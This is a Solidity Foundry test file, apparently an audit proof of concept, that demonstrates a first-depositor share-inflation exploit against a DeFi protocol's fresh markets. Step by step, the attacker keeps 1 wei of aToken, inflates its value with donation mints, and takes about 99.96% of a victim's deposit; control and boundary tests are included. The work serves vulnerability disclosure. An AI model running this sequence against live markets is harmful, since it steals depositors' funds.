// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;
import "./BaseD.sol";

/// Claim D-01 (chain): permissionless empty market (F-22) + aToken share-inflation rounding
/// (F-01/F-36) + floored aDex share denominator (F-13). End impact: the first honest depositor
/// (or swapper) of a fresh market loses ~100% of their base to a 1-wei attacker. Rated HIGH by
/// END IMPACT (base funds transferred from victim to attacker), with no time delay.
/// Real contracts: Covenant, LatentSwapLEX (+LatentSwapLogic/Uint512 libs), SynthToken,
/// CovenantCurator, ChainlinkOracle. Mocked: only the Chainlink aggregator feed and the two ERC20s.
contract DInflation is BaseD {
    function setUp() public { _deploy(30, 8000, 1.2e18, 365 days, 18, 6, 3000e8); }

    function _setupInflation() internal returns (uint256 eveStart) {
        eveStart = base.balanceOf(eve);
        // 1. attacker is first depositor of the (permissionlessly-created) market; keeps 1 wei aToken
        (uint256 a0, uint256 z0) = _mint(eve, 1e18);
        _redeem(eve, a0 - 1, z0);
        assertEq(aTok.totalSupply(), 1);
        assertEq(zTok.totalSupply(), 0);
        // 2. tiny base->zToken swap so later mints return zTokens > 0 (passes checkMintOutputs)
        _swap(eve, AssetType.BASE, AssetType.DEBT, 1e12, true);
        // 3. zero-output "donation" mints inflate per-wei aToken value (floored aDex share denom)
        for (uint256 i; i < 9; i++) {
            (uint256 a, ) = _mint(eve, (_baseSupply() * 9) / 10);
            assertEq(a, 0, "donation mint returns 0 aTokens");
        }
        assertEq(aTok.totalSupply(), 1);
        assertLe(_baseSupply(), uint256(1) << 60); // stays in no-cap small-market regime
    }

    /// Victim MINTS -> receives 0 aTokens, loses ~100% of deposit; attacker captures it.
    function test_D01_inflation_victimMintStolen() public {
        uint256 eveStart = _setupInflation();
        _tick(1 hours);
        uint256 aliceStart = base.balanceOf(alice);
        (uint256 va, uint256 vz) = _mint(alice, 0.5e18);
        assertEq(va, 0, "victim receives 0 aTokens");
        assertGt(vz, 0);
        _tick(1 hours);
        _redeem(alice, 0, vz);
        uint256 victimLoss = aliceStart - base.balanceOf(alice);
        emit log_named_uint("victim deposit (wei)", 0.5e18);
        emit log_named_uint("victim loss (wei)", victimLoss);

        _redeem(eve, 0, zTok.balanceOf(eve));
        _redeem(eve, 1, 0);
        int256 evePnl = int256(base.balanceOf(eve)) - int256(eveStart);
        emit log_named_int("attacker PnL (wei)", evePnl);

        assertGt(victimLoss, 0.49e18, "victim loses > 98% of a 0.5 WETH deposit");
        assertGt(evePnl, 0.49e18, "attacker nets the victim's deposit");
        // harm in numbers (step 05b): alice (victim) loses exactly this much WETH, eve (attacker) gains exactly the same
        assertEq(victimLoss, 499837081452725993, "alice loses 0.499837081452725993 WETH of her 0.5 WETH deposit");
        assertEq(evePnl, int256(victimLoss), "eve's net gain equals alice's loss, wei for wei");
        assertEq(victimLoss * 10_000 / 0.5e18, 9996, "loss = 99.96% (9996 bps) of alice's deposit");
    }

    /// Sound note: the equivalent base->leverage SWAP is NOT a theft vector; ValidationLogic
    /// (checkSwapOutputs) reverts a 0-output base-in swap (E_InsufficientAmount), so the victim's
    /// tx reverts (no loss). Only the MINT path is exploitable (checkMintOutputs allows 0 aTokens
    /// when zTokens>0). Kept here to document the boundary.
    function test_D01_sound_baseInSwapRevertsNotStolen() public {
        _setupInflation();
        _tick(1 hours);
        vm.prank(alice);
        vm.expectRevert(); // E_InsufficientAmount: 0-output base-in swap blocked
        cov.swap(SwapParams({marketId: mid, marketParams: mp, assetIn: AssetType.BASE, assetOut: AssetType.LEVERAGE, to: alice, amountSpecified: 0.5e18, amountLimit: 0, isExactIn: true, data: "", msgValue: 0}));
    }

    /// Control: into a normally-bootstrapped market the same deposit only loses fees.
    function test_D01_control_noAttack() public {
        _mint(bob, 1e18);
        _tick(1 hours);
        uint256 aliceStart = base.balanceOf(alice);
        (uint256 va, uint256 vz) = _mint(alice, 0.5e18);
        assertGt(va, 0);
        _tick(1 hours);
        _redeem(alice, va, vz);
        uint256 loss = aliceStart - base.balanceOf(alice);
        emit log_named_uint("control victim loss (fees only)", loss);
        assertLt(loss, 0.01e18);
    }
}
